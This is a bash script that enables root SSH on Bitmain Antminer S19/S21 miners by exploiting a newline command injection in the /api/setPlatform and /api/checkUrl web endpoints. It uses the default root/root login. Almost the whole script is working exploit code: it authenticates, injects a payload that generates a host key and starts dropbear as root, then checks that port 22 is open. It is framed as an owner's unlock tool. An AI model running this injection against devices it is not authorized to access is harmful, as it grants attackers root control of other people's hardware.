#!/bin/bash
# una-bmu-unlock.sh — enable SSH (dropbear) on Bitmain Antminer S19/S21 (.bmu devices)
#
# Uses the authenticated web-CGI command injection (newline injection) in
# /api/setPlatform (and /api/checkUrl on older builds) to run commands as root,
# then starts dropbear on port 22.
#
# This is the same class of bug the third-party firmware installers
# (Braiins OS, LuxOS, VNISH, ePIC) rely on. See bmu/README.md and
# RT-2026-002 for background.
#
# Usage:
#   ./una-bmu-unlock.sh <miner-ip> [password]
#
#   password defaults to "root" (Bitmain stock web login).
#
# Requirements:
#   - curl
#   - a Bitmain S19/S21 with stock firmware built before ~April 2024
#     (newer builds fixed the injection; see bmu/README.md)
#
# DISCLAIMER: use only on hardware you own. Provided "as is", no warranty.

set -u

IP="${1:?usage: $0 <miner-ip> [password]}"
PASS="${2:-root}"

BASE="http://$IP"

log() { printf '[%s] %s\n' "$(date +%H:%M:%S)" "$*"; }

# ---------------------------------------------------------------------------
# 1. Authenticate and grab a session token.
#    Stock Bitmain web UI uses digest auth (root/root). We try a couple of
#    common token endpoints; the exact one depends on the firmware generation.
# ---------------------------------------------------------------------------
log "Authenticating to $BASE ..."

# Try the modern JSON API login first (S19/S21 use a Bearer token).
TOKEN=""
for ep in "/api/login" "/cgi-bin/login.cgi"; do
  resp=$(curl -s -k --max-time 15 -u "root:$PASS" "$BASE$ep" 2>/dev/null)
  if [ -n "$resp" ]; then
    # look for a token field
    TOKEN=$(printf '%s' "$resp" | sed -n 's/.*"token"[[:space:]]*:[[:space:]]*"\([^"]*\)".*/\1/p')
    [ -n "$TOKEN" ] && break
  fi
done

# ---------------------------------------------------------------------------
# 2. Command injection via /api/setPlatform (newline injection).
#    The vulnerable code does:
#      $cmd = "fw_setenv miner_type ".$type.";systemctl restart dm-monitor";
#      shell_exec($cmd);
#    A newline in $type breaks out and runs our commands as root.
# ---------------------------------------------------------------------------
# Payload: generate a dropbear host key (if missing) and start dropbear on 22.
# We write a small helper to /tmp and run it, to keep the injected line short.
PAYLOAD='mkdir -p /etc/dropbear; [ -f /etc/dropbear/dropbear_rsa_host_key ] || dropbearkey -t rsa -f /etc/dropbear/dropbear_rsa_host_key; killall dropbear 2>/dev/null; dropbear -p 22 -r /etc/dropbear/dropbear_rsa_host_key'

log "Injecting via /api/setPlatform ..."

# The type value must pass the (commented-out) map check on vulnerable builds;
# we use a plausible platform string then break out with newlines.
TYPE="S19"

# Build the multipart/form-data body with embedded newlines in the type field.
# We use --data-binary with a raw body so the newlines survive.
BODY=$(printf 'type=%s\n%s\n' "$TYPE" "$PAYLOAD")

HDRS=(-H "Referer: $BASE/" -H 'Accept: application/json, text/plain, */*')
[ -n "$TOKEN" ] && HDRS+=(-H "Authorization: Bearer $TOKEN")

curl -s -k --max-time 30 -X POST "${HDRS[@]}" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-binary "$BODY" \
  "$BASE/api/setPlatform" 2>/dev/null

# ---------------------------------------------------------------------------
# 3. Fallback: /api/checkUrl (older builds).
# ---------------------------------------------------------------------------
log "Trying /api/checkUrl fallback ..."
BODY2=$(printf 'check_url=http://\n%s\n' "$PAYLOAD")
curl -s -k --max-time 30 -X POST "${HDRS[@]}" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-binary "$BODY2" \
  "$BASE/api/checkUrl" 2>/dev/null

# ---------------------------------------------------------------------------
# 4. Verify SSH is up.
# ---------------------------------------------------------------------------
log "Checking SSH on $IP:22 ..."
sleep 3
if timeout 5 bash -c "echo > /dev/tcp/$IP/22" 2>/dev/null; then
  log "SUCCESS: SSH (dropbear) is listening on $IP:22"
  log "Connect with: ssh root@$IP"
  log "  (older dropbear may need: -o KexAlgorithms=+diffie-hellman-group14-sha1 -o HostKeyAlgorithms=+ssh-rsa)"
else
  log "Port 22 not open yet. The injection may have failed (fixed firmware?)"
  log "See bmu/README.md for affected/fixed build dates."
  exit 1
fi
